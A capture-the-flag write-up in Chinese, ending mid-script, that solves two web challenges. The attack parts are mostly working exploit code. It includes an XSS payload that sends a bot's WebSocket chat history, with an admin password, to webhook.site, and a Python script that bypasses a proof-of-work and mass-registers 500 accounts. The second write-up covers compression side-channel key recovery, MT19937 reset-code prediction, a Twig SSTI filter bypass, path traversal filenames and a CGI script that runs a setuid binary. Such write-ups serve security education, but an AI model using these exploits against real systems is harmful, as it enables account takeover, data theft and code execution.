注册链到这里结束。

13\.确定提权无效

我们成功注册上账号之后，先到处浏览了一下，发现有和 ai 对话、申请 plus、提交报告这些选择，并且发现 ai 是拒绝回答一切敏感问题的，同时对话也要消耗额度。消耗 500w 的 token 可以获得 flag，同时还有 token 充值。

我们尝试抓包解码 JWT，发现我们的身份不是 admin，同时 HS256 算法也容易得到密钥是 `secret`，于是想到了提权。解码 jwt：

```Plain Text
{
 "user": "wp01@x.test",
 "role": "free",
 "is_admin": false,
 "balance": "¥0.00",
 "claims": {
  "sub": "2c9a3a27d44b2805e87a20fefc73f17d",
  "user": "wp01@x.test",
  "role": "user",
  "is_admin": false,
  "plan": "free",
  "quota": 2000,
  "balance": 0,
  "iat": 1796143803
 }
}
```

无论是通过改 claims 还是原型链污染都无法提高余额或者改身份。这里就有一点小巧思了，服务端其实只认 `sub` 字段，拿它去 session 表里查身份，并不看其他内容：

```Plain Text
def current_user():
    return SESSIONS.get(current_claims().get("sub", ""))
```

所以我们的重点不在提权上——改 `is_admin` / `role` / `quota` 全无效，只有改 `sub` 才有效，但 `sub` 是 32 位随机 hex，猜不出来。

同时经过数次和 ai 助手的对话，我们将自己的额度消耗完之后发现 flag 的进度条上升。于是为了提升账号额度，尝试申请成为 plus，申请之后提示后台审核。从之前的 `x-site` 给出的站点，可以发现 81 域便疑似后台。

这里尝试弱密码和 sql 注入均无效，提示 `Invalid username or password`，原样回显 username，可以想到 xss。账号输入 `<script>alert(1)</script>` 密码任意，成功弹窗。同时原本的 POST 也支持 GET 请求：

```Plain Text
GET /login?username=<script>alert(1)</script> 得到了弹窗
```

再联想到「报告反馈」是提交链接，于是这道题的思路就变成了 xss 触发 bot 点击得到关键信息。

---

14. 看 /chat 源码，算出子协议

在http://80\-96a4a929\-b68a\-42ef\-94ee\-d000807eda56\.challenge\.ctfplus\.cn/chat看源码发现：

```Plain Text
function openChannel(opts){
                opts = opts || {};
                var caps = [];
                if (opts.history !== false) {
                    caps.push(["ch","at"].join("") + ".v" + (1 << 1));
                }
                var scheme = (location.protocol === 'https:') ? 'wss://' : 'ws://';
                return new WebSocket(scheme + location.host + '/chat', caps);
            }
            function bindChannel(sock, hooks){
                sock.onopen = function(){ sock.send('READY'); };
                sock.onmessage = function(e){
                    var m = JSON.parse(e.data);
                    if (hooks && hooks.each) hooks.each(m);
                };
            }
            var ws = openChannel({ history: true });
            bindChannel(ws, { each: function(msg){
                if (msg.quota !== undefined) { setQuota(msg.quota); }
                if (msg.user && msg.content) { addMsg(msg.user, msg.content); }
            }});
            function sendMsg(){
                var inp = document.getElementById('msg-input');
                var v = inp.value.trim();
                if (!v) return;
                addMsg('You', v);
                ws.send(v);
                inp.value = '';
            }
```

`["ch","at"].join("")` = `"chat"`，`1 << 1` = `2`，拼起来得到 `chat.v2`，这是子协议名。

先用自己的号在 80 域验证一遍：

```Plain Text
var ws = new WebSocket('ws://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/chat', ['chat.v2']);
ws.onopen = () => ws.send('READY');
ws.onmessage = e => console.log(e.data);
```

拿到的是自己的聊天记录 \+ `{"quota": 2000}`。

关键之处在于`/chat` 是全局路由，不分站点

在 81 域同样能连：

```Plain Text
var ws = new WebSocket('ws://81-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/chat', ['chat.v2']);
```

服务端逻辑：

```Plain Text
@sock.route("/chat")            # 全局注册，不按站点隔离
def ws_chat(ws):
    _proto = request.headers.get("Sec-WebSocket-Protocol", "").split(",")
    _caps = set()
    for _p in _proto:
        if _p == "chat.v2":
            _caps |= {"history", "quota"}
        elif _p.startswith("chat."):
            _caps |= {"ping"}

    owner = (current_user() or "guest") if "history" in _caps else "guest"
```

不带 `chat.v2` 时 `_caps` 为空，`owner` 被强制设成 `guest`，即使带着 admin 的 cookie 也只给guest记录（`quota: 0`）。



同时反射型 XSS 挂在 81 域，所以 payload 里的 `location.host` 取到的是 `81-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn`，它连的是 81 的 `/chat`。

而 session 挂在父域：

```Plain Text
Set-Cookie: session=...; Domain=challenge.ctfplus.cn; HttpOnly; SameSite=Strict
```

所以：

```Plain Text
bot访问81时，浏览器发81的请求 → 自动带.challenge.ctfplus.cn的cookie
→ ws_chat里current_user()解出admin的sub
→ owner = "admin"
→ 收到READY就推admin的聊天历史
```



完整 payload

```Plain Text
<script>
(function(){
  // 子协议 ["ch","at"].join("") = "chat"，1 << 1 = 2 → "chat.v2"
  var caps = [["ch","at"].join("") + ".v" + (1 << 1)];
  var scheme = (location.protocol === 'https:') ? 'wss://' : 'ws://';
  var ws = new WebSocket(scheme + location.host + '/chat', caps);
  ws.onopen = function(){ ws.send('READY'); };
  ws.onmessage = function(e){
    new Image().src = 'https://webhook.site/你的token/?d='
                    + encodeURIComponent(e.data);
  };
  ws.onerror = function(){
    new Image().src = 'https://webhook.site/你的token/?e=wsfail';
  };
})();
</script>
```

然后把 url 编码放到 81 域的反射点里：

```Plain Text
http://81-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn/login?username=%3Cscript%3E%28function%28%29%7Bvar%20caps%3D%5B%5B%22ch%22%2C%22at%22%5D.join%28%22%22%29%2B%22.v%22%2B%281%3C%3C1%29%5D%3Bvar%20scheme%3D%28location.protocol%3D%3D%3D%27https%3A%27%29%3F%27wss%3A%2F%2F%27%3A%27ws%3A%2F%2F%27%3Bvar%20ws%3Dnew%20WebSocket%28scheme%2Blocation.host%2B%27%2Fchat%27%2Ccaps%29%3Bws.onopen%3Dfunction%28%29%7Bws.send%28%27READY%27%29%7D%3Bws.onmessage%3Dfunction%28e%29%7Bnew%20Image%28%29.src%3D%27https%3A%2F%2Fwebhook.site%2F%E4%BD%A0%E7%9A%84token%2F%3Fd%3D%27%2BencodeURIComponent%28e.data%29%7D%3B%7D%29%28%29%3B%3C%2Fscript%3E
```

然后把这个 URL 提交到 80 的 `/report`：

```Plain Text
POST /report HTTP/1.1
Host: 80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn
Content-Type: application/x-www-form-urlencoded

kind=1&url=http%3A%2F%2F81-96a4a929-...%2Flogin%3Fusername%3D%253Cscript%253E...
```

在 webhook 里得到 bot 和 ai 的聊天对话：

```Plain Text
{"user": "admin", "content": "帮我把 laoda 后台的登录信息记一下"}
{"user": "Assistant", "content": "已记录：账号 laoda，密码 337616"}
{"user": "admin", "content": "好，别丢了啊"}
{"user": "Assistant", "content": "放心，存在我的会话里了。"}
{"quota": 2000}
```

进入后台，发现关键点：

POST /approve\_all   一键同意所有 Plus 申请
POST /aggregate     把所有 Plus 账号的额度反代成一把 agg\-key
GET  /laoda/state   查看 agg / agg\_quota / plus 账号表

`/laoda/state` 返回：

\{"agg": "", "agg\_quota": 0, "plus": \{\}\}

后台的逻辑是：每个 Plus 账号 = 10000 额度，`/aggregate` 把它们的额度聚合成一把 `agg-<hex>` 的 key。所以要凑 5,000,000 需要 500 个 Plus 账号。

于是流程变得一目了然：

批量注册 500 个账号
每个账号 POST /account/plus 申请
laoda 后台 POST /approve\_all 一次性批准
laoda 后台 POST /aggregate 聚合
用自己的号 POST /chat/key 换成 agg\-key
POST /chat/beat 一次清空
GET /api/quota 拿 flag

最后抓 sdk\.js，还原 PoW 算法

抓包发现 `openai-sentinel-token` 的算法在 `/sentinel/20260810913b/sdk.js` 里

```Plain Text
const s = function(t) {
    const n = j;
    let e = 2166136261;
    for (let r = 0; r < t.length; r++)
        e ^= t.charCodeAt(r), e = Math[n(27)](e, 16777619) >>> 0;
    e ^= e >>> 16,
    e = Math[n(27)](e, 2246822507) >>> 0,
    e ^= e >>> 13,
    e = Math[n(27)](e, 3266489909) >>> 0,
    e ^= e >>> 16,
    (e >>> 0)[n(34)](16).padStart(8, "0")
}(n + c);
return s[i(66)](0, e[i(3)]) <= e ? c + "~S" : null;
```

这四个数字得意义：

翻译成可读的js 代码：

```Plain Text
const s = (function (input) {
    let h = 2166136261;
    for (let i = 0; i < input.length; i++) {
        h ^= input.charCodeAt(i);
        h = Math.imul(h, 16777619) >>> 0;
    }
    h ^= h >>> 16;
    h = Math.imul(h, 2246822507) >>> 0;
    h ^= h >>> 13;
    h = Math.imul(h, 3266489909) >>> 0;
    h ^= h >>> 16;
    return (h >>> 0).toString(16).padStart(8, "0");
})(seed + payload);

// e 是 difficulty 字符串（"0667e1"），e[i(3)] 就是 e.length = 6
// 取 hash 前 6 位，和 difficulty 做字符串比较
return s.substr(0, difficulty.length) <= difficulty
     ? "gAAAAAB" + payload + "~S"      // 前缀 gAAAAAB 是硬编码，后缀 ~S
     : null;
```

几个要点：

- `payload` = `base64(JSON.stringify(26 个数字))`

- 数组第 4 位（index 3）是枚举的 attempt

- 第 10 位（index 9）是计算耗时，服务端不校验

- 只有 `hash(seed + payload)` 参与校验，数组其它数字随便填

---

然后用 python 离线算 token

```Plain Text
import base64
import json

import requests

SENT = "http://83-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn"
APP  = "http://80-96a4a929-b68a-42ef-94ee-d000807eda56.challenge.ctfplus.cn"


def hash_hex(s: str) -> str:
    h = 2166136261
    for c in s:
        h = ((h ^ ord(c)) * 16777619) & 0xFFFFFFFF
    h ^= h >> 16
    h = (h * 2246822507) & 0xFFFFFFFF
    h ^= h >> 13
    h = (h * 3266489909) & 0xFFFFFFFF
    h ^= h >> 16
    return format(h & 0xFFFFFFFF, "08x")


def solve(seed: str, difficulty: str) -> str:
    data = [0, 0, 8, 0, 0, 1920, 1080, -480, 0, 0] + [0] * 16
    for attempt in range(500000):
        data[3] = attempt
        payload = base64.b64encode(
            json.dumps(data, separators=(",", ":")).encode()
        ).decode()
        if hash_hex(seed + payload)[:len(difficulty)] <= difficulty:
            return "gAAAAAB" + payload + "~S"
    raise RuntimeError("pow miss")


if name == "main":
    s = requests.Session()
    csrf = s.get(APP + "/api/auth/csrf").json()["csrfToken"]

    r = s.post(SENT + "/backend-api/sentinel/req",
               json={"p": APP, "id": "oai-did", "flow": "oauth_create_account"})
    p = r.json()["proofofwork"]
    print("seed       =", p["seed"])
    print("difficulty =", p["difficulty"])

    tok = solve(p["seed"], p["difficulty"])
    print("token      =", tok)

    r = s.post(APP + "/api/auth/signin/openai",
               headers={"openai-sentinel-token": tok},
               data={"csrfToken": csrf, "callbackUrl": APP + "/", "json": "true"})
    print("signin     =", r.status_code, r.text[:100])
```

得到：

```Plain Text
seed       = 0.8747803542089877
difficulty = 0667e1
token      = gAAAAABWzAsMCw4LDcxLDAsMTkyMCwxMDgwLC00ODAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDAsMCwwLDBd~S
signin     = 200 {"url": "//82-96a4a929-....challenge.ctfplus.cn/api/accounts/authorize?..."}
```

四个 flow `oauth_create_account` / `authorize_continue` / `username_password_create` / `email_otp_validate` 各自取一次 seed 再算一次：

四个token只有base64 里第4个数字不同其余完全一样。

于是我们得到了完整的协议注册的流程，以下是全流程自动化协议

```Plain Text
import argparse
import base64
import json
import re
import sys
import threading
import time
import urllib.parse
from concurrent.futures import ThreadPoolExecutor

import requests

requests.packages.urllib3.disable_warnings()
sys.stdout.reconfigure(encoding="utf-8")

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36")

LOCK = threading.Lock()
OK = [0]
FAIL = [0]


# ======================== PoW ========================

def hash_hex(s: str) -> str:
    h = 2166136261
    for c in s:
        h = ((h ^ ord(c)) * 16777619) & 0xFFFFFFFF
    h ^= h >> 16
    h = (h * 2246822507) & 0xFFFFFFFF
    h ^= h >> 13
    h = (h * 3266489909) & 0xFFFFFFFF
    h ^= h >> 16
    return format(h & 0xFFFFFFFF, "08x")


def solve(seed: str, difficulty: str) -> str:
    data = [0, 0, 8, 0, 0, 1920, 1080, -480, 0, 0] + [0] * 16
    for attempt in range(500000):
        data[3] = attempt
        payload = base64.b64encode(
            json.dumps(data, separators=(",", ":")).encode()).decode()
        if hash_hex(seed + payload)[:len(difficulty)] <= difficulty:
            return "gAAAAAB" + payload + "~S"
    raise RuntimeError("pow miss")


# ======================== 注册 ========================

class Ctx:
    def init(self, url: str):
        self.U = url.split("//")[-1].split("/")[0]
        if not self.U.startswith("80-"):
            self.U = "80-" + self.U.lstrip("0123456789-").lstrip("-")
        self.SUF = self.U[3:]
        self.APP = "http://80-" + self.SUF
        self.LAODA = "http://81-" + self.SUF
        self.SENT = "http://83-" + self.SUF


def tok(s, ctx, flow):
    r = s.post(ctx.SENT + "/backend-api/sentinel/req",
               json={"p": ctx.APP, "id": "oai-did", "flow": flow}, timeout=20)
    p = r.json()["proofofwork"]
    return {"openai-sentinel-token": solve(p["seed"], p["difficulty"])}


def register(ctx, email, pw="pass1234"):
    s = requests.Session()
    s.verify = False
    s.headers["User-Agent"] = UA

    csrf = s.get(ctx.APP + "/api/auth/csrf", timeout=20).json()["csrfToken"]
    s.get(ctx.APP + "/api/auth/providers", timeout=20)

    j = s.post(ctx.APP + "/api/auth/signin/openai",
               headers=tok(s, ctx, "oauth_create_account"), timeout=25,
               data={"csrfToken": csrf, "callbackUrl": ctx.APP + "/",
                     "json": "true"}).json()
    if "url" not in j:
        raise RuntimeError("signin failed: %s" % j)

    url = j["url"]
    url = ("http:" + url) if url.startswith("//") else url
    A = "http://" + urllib.parse.urlparse(url).netloc

    html = s.get(url, timeout=20).text

    def val(n):
        m = re.search(r"name=['\"]%s['\"] value=['\"]([^'"]*)['\"]" % n, html)
        return m.group(1) if m else ""

    st, ru, ci = val("state"), val("redirect_uri"), val("client_id")

    s.post(A + "/api/accounts/authorize/continue",
           headers=tok(s, ctx, "authorize_continue"), timeout=25,
           data={"username": email, "state": st,
                 "redirect_uri": ru, "client_id": ci})

    s.post(A + "/api/accounts/user/register",
           headers=tok(s, ctx, "username_password_create"), timeout=25,
           data={"username": email, "password": pw, "state": st,
                 "redirect_uri": ru, "client_id": ci}, allow_redirects=False)

    s.get(A + "/email-verification", timeout=20)
    s.get(A + "/api/accounts/email-otp/send", timeout=20)

    r = s.post(A + "/api/accounts/email-otp/validate",
               headers=tok(s, ctx, "email_otp_validate"), timeout=25,
               data={"code": "123456"}, allow_redirects=False)

    loc = r.headers.get("Location")
    if not loc:
        raise RuntimeError("no Location after otp")

    u = (loc if loc.startswith("http")
         else ("http:" + loc) if loc.startswith("//") else ctx.APP + loc)
    s.get(u, timeout=20, allow_redirects=False)

    me = s.get(ctx.APP + "/api/me", timeout=20).json()
    if me.get("user") != email:
        raise RuntimeError("login verify failed: %s" % me)

    return s, me


# ======================== stage1: XSS ========================

def build_payload(hook):
    return (
        '<script>(function(){'
        'var caps=[["ch","at"].join("")+".v"+(1<<1)];'
        'var scheme=(location.protocol==="https:")?"wss://":"ws://";'
        'var ws=new WebSocket(scheme+location.host+"/chat",caps);'
        'ws.onopen=function(){ws.send("READY")};'
        'ws.onmessage=function(e){'
        'new Image().src="' + hook + '/?d="+encodeURIComponent(e.data)'
        '};'
        'ws.onerror=function(){'
        'new Image().src="' + hook + '/?e=fail"'
        '};'
        '})();</script>'
    )


def stage1(ctx, hook):
    email = "boss%d@x.test" % int(time.time())
    print("[1] 注册主号 %s" % email)
    s, me = register(ctx, email)
    print("    sub =", me["claims"]["sub"])

    target = ctx.LAODA + "/login?username=" + urllib.parse.quote(build_payload(hook), safe="")
    print("[1] 投递 payload, len =", len(target))
    r = s.post(ctx.APP + "/report", data={"kind": "1", "url": target}, timeout=20)
    print("    report:", r.status_code, "| 已收到:", "已收到" in r.text)
    return s, email


# ======================== stage2: 读 hook ========================

def stage2(hook, timeout=120):
    uuid = hook.rstrip("/").split("/")[-1]
    api = "https://webhook.site/token/%s/requests?sorting=newest" % uuid
    print("[2] 轮询 %s" % api)

    t0 = time.time()
    while time.time() - t0 < timeout:
        try:
            d = requests.get(api, timeout=20).json()
            for x in d.get("data", []):
                q = x.get("query") or {}
                for v in q.values():
                    m = re.search(r"密码\s*(\d{6})", str(v))
                    if m:
                        pw = m.group(1)
                        print("[2] laoda 密码 =", pw)
                        return pw
        except Exception as e:
            print("    poll err:", e)
        time.sleep(6)
    raise RuntimeError("hook 超时，没拿到 laoda 密码")


# ======================== stage3: 批量注册 ========================

def one(ctx, i, prefix):
    email = (prefix + "%05d@x.test") % i
    try:
        s, me = register(ctx, email)
        s.post(ctx.APP + "/account/plus", timeout=20)
        with LOCK:
            OK[0] += 1
            if OK[0] % 20 == 0:
                print("    ok=%d fail=%d" % (OK[0], FAIL[0]))
        return email
    except Exception as e:
        with LOCK:
            FAIL[0] += 1
        return None


def stage3(ctx, n, workers, prefix):
    print("[3] 批量注册 %d 个（并发 %d）" % (n, workers))
    emails = []
    with ThreadPoolExecutor(max_workers=workers) as ex:
        for r in ex.map(lambda i: one(ctx, i, prefix), range(n)):
            if r:
                emails.append(r)
    print("[3] 完成 ok=%d fail=%d" % (len(emails), FAIL[0]))
    return emails


# ======================== stage4: 后台 + flag ========================

def stage4(ctx, laoda_pw, first_email):
    L = requests.Session()
    L.verify = False
    L.headers["User-Agent"] = UA

    r = L.post(ctx.LAODA + "/login",
               data={"username": "laoda", "password": laoda_pw},
               timeout=20, allow_redirects=False)
    print("[4] laoda login:", r.status_code, "| cookie:", bool(L.cookies.get("laoda")))

    L.post(ctx.LAODA + "/approve_all", timeout=30)

    html = L.get(ctx.LAODA + "/", timeout=30).text
    accts = re.findall(r"name=['\"]acct['\"] value=['\"]([^'"]+)['\"]", html)
    print("[4] plus 账号:", len(accts))

    L.post(ctx.LAODA + "/aggregate", data=[("acct", a) for a in accts], timeout=120)
    st = L.get(ctx.LAODA + "/laoda/state", timeout=20).json()
    print("[4] agg=%s quota=%s" % (st.get("agg"), st.get("agg_quota")))

    W = requests.Session()
    W.verify = False
    W.headers["User-Agent"] = UA
    W.post(ctx.APP + "/login", data={"username": first_email, "password": "pass1234"},
           timeout=20)
    W.post(ctx.APP + "/chat/key", data={"key": st["agg"]}, timeout=30)
    W.post(ctx.APP + "/chat/beat", timeout=120)

    q = W.get(ctx.APP + "/api/quota", timeout=20).json()
    print("[4] drained=%s target=%s" % (q.get("drained"), q.get("target")))
    print("[+] FLAG:", q.get("flag") or "(未达标)")
    return q


# ======================== main ========================

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True, help="80-<uuid>.challenge.ctfplus.cn")
    ap.add_argument("--hook", required=True, help="https://webhook.site/<uuid>")
    ap.add_argument("--accounts", type=int, default=500)
    ap.add_argument("--workers", type=int, default=4)
    ap.add_argument("--prefix", default="q")
    ap.add_argument("--laoda-pw", default="", help="已知 laoda 密码时跳过 stage1/2")
    args = ap.parse_args()

    ctx = Ctx(args.url)
    print("目标: %s" % ctx.APP)

    if args.laoda_pw:
        pw = args.laoda_pw
        _, first = register(ctx, "boss%d@x.test" % int(time.time()))
    else:
        _, first = stage1(ctx, args.hook)
        pw = stage2(args.hook)

    emails = stage3(ctx, args.accounts, args.workers, args.prefix)
    if not emails:
        raise RuntimeError("没有成功的账号")

    stage4(ctx, pw, emails[0])


if name == "main":
    main()
```





<a id="week-4"></a>

## WEEK4

<a id="challenge-87"></a>

### 账号中心

题目类型：Web（黑盒） 容器环境：Apache \+ php\-fpm \+ APCu \+ mod\_cgi，PHP 8\.3 Flag 位置：容器内 /flag，权限 root:root 0400，仅 setuid 的 /readflag 可读 涉及知识点：deflate/LZ77 压缩侧信道、MT19937 伪随机预测、Twig 模板注入与输入过滤绕过、路径穿越、disable\_functions 的作用边界、CGI 旁路、setuid 语义

一、信息收集

题目入口是一个账号中心，功能为注册、登录、忘记密码、我的账号、数据导出。逐项访问后有几处需要记录。

/flag\.bak 可直接访问，内容为 SYC\{th1s\_1s\_n0t\_th3\_r34l\_fl4g\_d0nt\_subm1t\}，属于诱饵，不是最终答案。

访问任意不存在的路径返回 200 \{"status":"ok"\}，说明应用做了统一兜底处理，目录枚举无法通过状态码区分路径是否存在。

/cgi\-bin/ 返回 403 而非 404。404 表示资源不存在，403 表示资源存在但拒绝访问，因此可确认该目录存在，且由 Apache 接管。

所有响应头均携带 X\-Powered\-By: PHP/7\.4\.33 与 X\-Worker: \<pid\>。前者与实际运行版本（PHP 8\.3）不一致，属于伪造指纹；后者为 php\-fpm 的 worker 进程号。

/openapi\.json 返回一份接口文档，列出 /api/v2/admin/flag 等路径，但这些接口并不存在，属于误导信息。/data/app\.db、/init\.php、/vendor/\* 均返回 403，说明这些路径已被显式封禁。

个人资料页展示的 API Key 为掩码形式：sk\_\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*\*8e3e。该固定前缀 sk\_ 是后续利用的必要条件。

二、导出接口构成压缩侧信道

数据导出接口为 GET /export?prefix=\<string\>，响应类型为 application/gzip。改变 prefix 取值，响应长度随之变化：

代码块

```Plain Text
prefix=''      -> 52
prefix='sk_'   -> 54
prefix='sk_0'  -> 55
prefix='sk_a'  -> 55
```

该行为说明服务端将固定内容与用户输入拼接后一并压缩，形式为：

```Plain Text
echo gzcompress($prefix_fixed . $api_key . $prefix, 6);
```

deflate 的核心是 LZ77：在 32KB 滑动窗口内查找此前出现过的相同字节串，命中则替换为（长度, 距离）对，替代原文字节。因此当用户输入与此前内容重合时输出体积下降，否则按字面量编码。压缩后的字节数由此成为一个可观测侧信道。

该侧信道的可靠性高于时间侧信道：gzcompress 是纯函数，相同输入必然产生相同输出，长度差异是确定的 1 字节，不受网络抖动与并发影响。

逐字符试探会出现一个问题：以 sk\_ 为已知前缀，对其后第一个字符尝试 0\-f 共 16 个候选，所得长度完全一致（均为 55）。原因在 zlib 的匹配策略：

```Plain Text
#define MIN_MATCH  3
#define MAX_MATCH  258
```

长度小于 3 的匹配不会被编码，因为短匹配的编码开销大于字面量。仅已知 1 个待猜字符时，猜中产生的匹配长度为 1，不会进入匹配分支，因此没有信号。

结论是：要使该侧信道产生信号，必须已掌握至少 3 个字符。API Key 的固定前缀 sk\_ 恰好满足该条件，资料页的掩码同样以 sk\_ 开头。现实中的 API Key 普遍带有此类固定前缀（sk\_、ghp\_、AKIA），产品惯例在此恰好满足了 zlib 的最小匹配长度。

据此实施逐字符恢复：每次在 16 个 hex 候选中取压缩长度最短者，向后推进 32 个字符。完整密钥长度为 35 字符，约需 560 次请求；按实测每请求约 200ms 计，总耗时 1 至 2 分钟。

实施中有两个工程问题需处理。其一，部分位置会出现两个候选产生相同长度的情况（压缩块边界抖动），按字典序固定取值会稳定选错并导致后续全错，正确做法是在最小值候选中随机选取，并在恢复完成后用 /api/nonce 校验密钥有效性，无效则重试。其二，代理层存在偶发 502，脚本需带重试，否则会中途中断。

三、nonce 接口的作用

恢复出的密钥用于请求 /api/nonce，该接口要求请求头 X\-Api\-Key，未提供时返回 401：

```Plain Text
GET /api/nonce  ->  {"nonce": 1009807870, "worker": 77}
```

该接口是「获取验证码」功能的后端实现。验证码需与账号绑定，因此要求提供密钥。设计上，第一阶段的成果在此成为进入下一阶段的凭据。

四、MT19937 与时间种子

nonce 每次请求都在变化，但同一秒内的多次请求会返回相同的值。结合响应头中的 Date（服务器时间），可判断每次请求都会以当前时间重新播种，实现形式为：

代码块

```Plain Text
mt_srand((int) time());
```

MT19937 是确定性伪随机数发生器：内部状态为 624 个 32 位字，取数时先 twist 再做 tempering，给定种子后整个输出序列唯一确定。种子取值为当前秒，意味着种子空间从 2^32 缩减为可用少量候选覆盖的窗口，无需暴力搜索：以 Date 为中心枚举 ±5 秒，逐个计算 mt\_rand\(\)，与观测到的 nonce 相等者即为该秒的种子。

此处需注意 PHP 的取值映射：mt\_rand\(\) 无参数时返回的是 32 位输出的高 31 位（即 raw \>\> 1），因为 MT\_RAND\_MAX 为 2^31\-1。重放脚本必须遵循该映射，否则结果无法对齐。实现时可先用 PHP 的 mt\_srand\(固定值\) 生成参考序列，再与自写实现逐位比对。

下一步需要获取管理员的重置码。忘记密码流程为：提交邮箱后服务端生成重置码并保存，正常情况下通过邮件下发。其实现为同一种子的后续输出：

```Plain Text
mt_srand((int) time());
mt_rand();                                        // 第 1 个输出，用于 nonce
$code = substr(md5((string) mt_rand()), 0, 16);   // 第 2 个输出，即重置码
```

即 nonce 对应第 1 个输出，重置码对应第 2 个输出。由任意一个 nonce 即可推出同一秒内的重置码：以该秒为种子重放，跳过第 1 个输出，取第 2 个输出并计算 md5 前 16 位。

利用方式为卡秒：先预测某一秒的重置码，再在那一秒内触发 /forgot。

此处存在一个常见误解：容易认为 /forgot 与 /reset 必须在同一秒内完成。实际上重置码生成后存入 worker 的 APCu 缓存，有效期 30 分钟；/reset 仅将其与用户提交值比对。因此唯一约束是「/forgot 执行的那一秒必须与预测一致」，/reset 可在之后任意时刻执行。按「两请求同秒」实现时，网络延迟会导致跨秒，实测连续 10 次均失败。

此外还需处理时钟偏差：Date 仅有秒级精度，叠加网络延迟后预测的目标秒可能与实际相差 1 秒。可行做法是同时计算 target\-1、target、target\+1、target\+2 四个候选码，在 target\+0\.35s（避开整秒边界）发送 /forgot，随后依次尝试 /reset，命中者即为实际种子。该实现首次尝试即成功。

重置管理员密码后可登录进入管理台，其中提供两个功能：公告模板预览、导出报表。

五、Twig 模板注入与输入过滤绕过

公告模板预览使用 Twig 渲染。提交 \{\{7\*7\}\} 返回 49，确认存在模板注入；提交 \{\{\_self\}\} 返回空，说明下划线被移除，实现形式为：

```Plain Text
$source = str_replace('_', '', $_POST['tpl']);
$twig->createTemplate($source)->render([]);
```

该过滤只作用于输入文本。模板语言在运行时求值，因此只要能在求值阶段构造出下划线，即可还原任意标识符。Twig 的 format 过滤器等价于 sprintf，其中 %c 将整数按 ASCII 码转为字符，95 即下划线：

```Plain Text
{% set u = "%c"|format(95) %}
```

结合 map 过滤器（对数组每个元素调用指定 callable，callable 可为函数名字符串），可构造任意单参数函数调用：

```Plain Text
{% set u = "%c"|format(95) %}
{% set fn = "file" ~ u ~ "get" ~ u ~ "contents" %}
{% set out = ["/etc/hostname"]|map(fn)|first %}
{{ out }}
```

返回结果为容器 hostname，确认获得任意文件读取能力。此后读取 Apache 的 vhost 配置，确认 /cgi\-bin/ 通过 ScriptAlias 指向 /usr/lib/cgi\-bin，且启用了 Options \+ExecCGI，为最后一步提供依据。

六、导出报表的路径穿越

导出报表接口接收 filename 与 note，note 内容原样写入文件，路径为 `DIR . '/storage/reports/' . $safe`，写入后执行 chmod 0777。路径过滤仅一行：

```Plain Text
$safe = preg_replace('#\.\./#', '', $filename);
```

该过滤基于原文单遍替换：正则在原始字符串上匹配，替换后不会对结果再次扫描。因此 \.\.\.\.// 的匹配从第 3 个字符开始：

```Plain Text
原文:  . . . . / /
匹配:      [ . . / ]
删除后:  . . /         即 ../
```

每段 \.\.\.\.// 均塌缩为一个 \.\./。

写入目录为 /var/www/html/storage/reports/，回溯至根目录需 5 层：

```Plain Text
reports -> storage -> html -> www -> var -> /
```

少一层会落到 /var/www/\.\.\.，写入失败并返回「目标位置不可写」。因此 filename 取：

```Plain Text
....//....//....//....//....//usr/lib/cgi-bin/x1a2b3c
```

其中 x1a2b3c 为任意文件名，仅作示例。该目录下无需特定扩展名即可执行（ScriptAlias 与 ExecCGI 对所有文件生效），实际利用时可取随机串以避免与已存在的文件冲突；写入与访问须使用同一文件名。

note 内容即后续要执行的 CGI 脚本。此处需注意：file\_put\_contents 创建文件默认权限为 0644，不含可执行位，execve 无法执行；应用中额外的 chmod 0777（原意为让下载脚本可读）提供了可执行位，使该步骤能够衔接后续执行。

七、CGI 旁路获取 flag

此时已具备管理员权限、任意文件读与任意文件写，但 flag 仍不可得：

```Plain Text
/flag        -> root:root 0400       www-data 不可读
/readflag    -> setuid root 4755     仅该程序可读 /flag
FLAG         -> 启动脚本已 unset      /proc/*/environ 亦不含
```

即读取文件不足以获取 flag，必须创建进程执行 /readflag。这是题目的收口设计，将文件读取与代码执行用权限严格分离。

php\.ini 禁用了所有可创建进程的函数：

```Plain Text
disable_functions = system, exec, shell_exec, proc_open, popen, passthru, pcntl_exec, putenv, mail ...
```

disable\_functions 的作用机制是在 PHP 启动时将函数名登记至禁用表，调用时由 zend 层直接报错。其作用范围仅限 PHP 解释器内部的函数调用，不影响 Apache 自身的 fork/execve、已存在的进程，以及文件系统的可执行位。

Apache 的 CGI 正是由 Apache 创建进程执行脚本：请求 /cgi\-bin/x 时，由 Apache fork 子进程执行 /usr/lib/cgi\-bin/x，PHP 不参与其中。因此 disable\_functions 对该路径无效。

脚本内容如下：

```Plain Text
#!/bin/sh
printf 'Content-Type: text/plain\r\n\r\n'
/readflag
```

其中 Content\-Type 一行是 CGI 协议要求：CGI 程序的 stdout 即为 HTTP 响应体，必须先输出响应头与空行，再输出正文。缺失该行时 Apache 报 malformed header from script，返回 500。

/readflag 权限为 4755（\-rwsr\-xr\-x root root），其中的 s 即 setuid 位。execve 执行 setuid 程序时进程 euid 变为文件属主（root），因此程序内部 fopen\("/flag"\) 具有 root 权限，可读取 0400 文件。该机制将「能创建进程」转化为「能读取 flag」。

访问 /cgi\-bin/x1a2b3c 得到：

```Plain Text
SYC{sh3ll_w17h0u7_4_5h3ll}
```

下面是完整exp

```Plain Text
"""
用法：python solve.py http://<平台地址>

链路：
  1) 压缩 oracle 恢复 API Key（35 字符：sk_ + 32 hex）
  2) /api/nonce 泄露 mt_rand() 输出与 X-Worker
  3) 每个请求都按当前秒 mt_srand()：枚举服务器时间附近的秒级种子，
     预测重置码，在目标秒内触发 /forgot（/reset 不必同秒）
  4) 后台 Twig SSTI（_ 被过滤）→ 任意文件读
  5) 导出报表路径穿越 → 写 CGI 脚本
